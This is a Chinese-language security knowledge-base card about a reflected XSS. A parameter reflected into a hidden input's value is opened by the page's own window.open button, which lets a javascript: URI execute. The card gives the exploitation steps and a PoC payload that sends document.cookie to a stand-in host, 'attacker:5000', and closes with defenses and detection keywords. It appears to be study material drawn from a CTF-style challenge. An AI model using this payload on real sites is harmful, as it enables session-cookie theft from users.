---
id: web-generic-xss-hidden-input-value-window-open-javascript-uri
title: 反射进 hidden input 的参数被页面按钮 onclick 的 window.open(value) 当 URL 打开：注入 javascript:location.href=…+document.cookie 伪协议执行 XSS
type: scenario
domain: web
path: web/generic/xss
technique: hidden-input-value-window-open-javascript-uri-sink
tags:
- xss
- reflected-xss
- javascript-uri
- window.open
- hidden-input
- dom-sink
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1462
  verified_at: '2026-12-21T07:55:42+08:00'
  notes: 已对照原文全文与 xss16 响应截图核对：q 反射进 hidden input value 且尖括号被 HTML 实体编码、button onclick 为 window.open(document.querySelector(#url).value)、javascript:location.href=…+document.cookie 载荷与 %2B 写法均与原文截图一致；正文无靶站域名、作者名与个人博客域名。dedup 复核结论 new（related 8 为 location.href/form.action DOM sink、Edmodo hidden input 属性闭合、iframe/frame 注入、RPO 等，均非同一条链），append_scenario 独立成卡理由成立；1 份同链草稿已 reject。未验证点：未复跑。
url: /docs/web/generic/xss/web-generic-xss-hidden-input-value-window-open-javascript-uri/
draft: false
kb_aliases:
- hidden input value window.open javascript 伪协议
- window.open 反射值 javascript: XSS
- document.querySelector('#url').value window.open
- javascript:location.href 反射型 XSS
- 隐藏字段值 DOM sink XSS
---

## 一句话结论

页面把 `q` 参数反射进隐藏字段 `<input type="hidden" id="url" value="…">`（`<>` 被 HTML 实体编码，打不了标签注入），而页面自带按钮的 onclick 是 `window.open(document.querySelector('#url').value)`——把该 value 当 URL 交给 `window.open()`；于是传 `q=javascript:location.href=`http://attacker:5000/?`+document.cookie`（URL 里 `+` 写成 `%2B`），点按钮时 `window.open('javascript:…')` 在新窗口（继承同源）执行伪协议里的代码，把当前页 `document.cookie` 带出。

## 原理

- **反射点被实体编码**：`q=<alert>` 时响应为 `<input type="hidden" id="url" value="&lt;alert&gt;">`，引号/尖括号已被转义，常规闭合属性注入 `<script>` 走不通。
- **页面自带的 DOM sink**：模板里还有 `<button id="target" onclick="window.open(document.querySelector('#url').value)">button</button>`——按钮把隐藏字段的 value 原样当 URL 打开。q 虽然只能以「纯文本值」形式落地，却正好流进了 `window.open()` 这个导航 sink。
- **`javascript:` 伪协议经 window.open 执行**：`window.open('javascript:…')` 打开的新窗口继承 opener 的源，伪协议代码在该源上下文中执行；代码里 `location.href='http://attacker/?'+document.cookie` 读到的就是目标页自己的 `document.cookie`（而不是攻击者页的）。
- **字符细节**：payload 在 URL 里 `+` 必须写成 `%2B`，否则被 URL 解码成空格（文章在后续几关反复强调这一点）；字符串可用单引号/反引号，视过滤而定。

## 触发条件

- 参数（如 `q`）被反射进隐藏 input 的 value（HTML 实体编码也不影响）。
- 页面 JavaScript 把该 value 传给 `window.open()`（或 `location.href`、`form.action` 等导航 sink），由按钮点击或自动逻辑触发。
- 受害者（或挑战 bot）会点击按钮 / 执行该 onclick；页面的 `document.cookie` 无 HttpOnly。

## 利用步骤

1. 提交 `q=<alert>`：看响应——`value="&lt;alert&gt;"` 说明输出被实体编码，同时发现 `<button onclick="window.open(document.querySelector('#url').value)">` 按钮。
2. 提交 `q=javascript:location.href=`http://attacker:5000/?`%2Bdocument.cookie`：隐藏字段 value 变成该伪协议串（可回显确认）。
3. 点页面上的 button：`window.open` 以该串为 URL，同源新窗口执行 `location.href='http://attacker:5000/?'+document.cookie`。
4. 攻击者服务器收到带 cookie 的请求（文章下一关 xss17 用同一套手法同样通过）。

## PoC

```text
# 1) 探测：输出被实体编码 + 页面按钮把 value 交给 window.open
?q=<alert>
→ <input type="hidden" id="url" value="&lt;alert&gt;">
  <button id="target" onclick="window.open(document.querySelector('#url').value)">button</button>

# 2) 伪协议：+ 在 URL 里要写 %2B
?q=javascript:location.href=`http://attacker:5000/?`%2Bdocument.cookie
→ 隐藏字段 value = javascript:location.href=`http://attacker:5000/?`+document.cookie
→ 点按钮后 window.open(...) 同源执行 → 外带 document.cookie
```

## 变体与关联

- 同族 DOM sink：[[web-generic-xss-dom-js-scheme-navigation-sink]]（查询参数直接进 `location.href`/`form.action` 无协议白名单 → `javascript:` 执行）、[[web-generic-xss-implicit-global-whitelist-bypass-window-open]]（`window.open` 打开 javascript: URI 绕过白名单）、[[web-generic-xss-facebook-login-sdk-postmessage-javascript-url-window-open]]（postMessage 注入 javascript: URL 到 window.open）。
- 若 value 未被实体编码，可直接闭合属性注入 `<script>`（参见 [[web-generic-xss-edmodo-bookmarklet-login-url-hidden-input-breakout]]）。
- 相关：`document.querySelector(...).value` 被 `eval`/`location.href`/`innerHTML` 使用都属于同一类「反射值 → 页面自带 DOM sink」；`javascript:` 也可以用 `data:`/`data:text/html` 替代（视浏览器与 sink 而定）。
- 若按钮不可点而报错，可看 onclick 是否也可被 `autofocus onfocus=...` 等方式自动触发（本关是按钮点击）。

## 检测与防御

- 防御：输出统一 HTML 实体编码（本关已做，仍被打穿说明编码不是终点）；对进入 `window.open`/`location.href` 的值做协议白名单（仅 http/https），绝不把不可信值当 URL；避免 `window.open(value)` 这类把 DOM 文本直接当 URL 的写法。
- 检测：q 等参数出现 `javascript:`、`data:`、`location.href`、`document.cookie` 关键字；隐藏字段 value 含伪协议串。
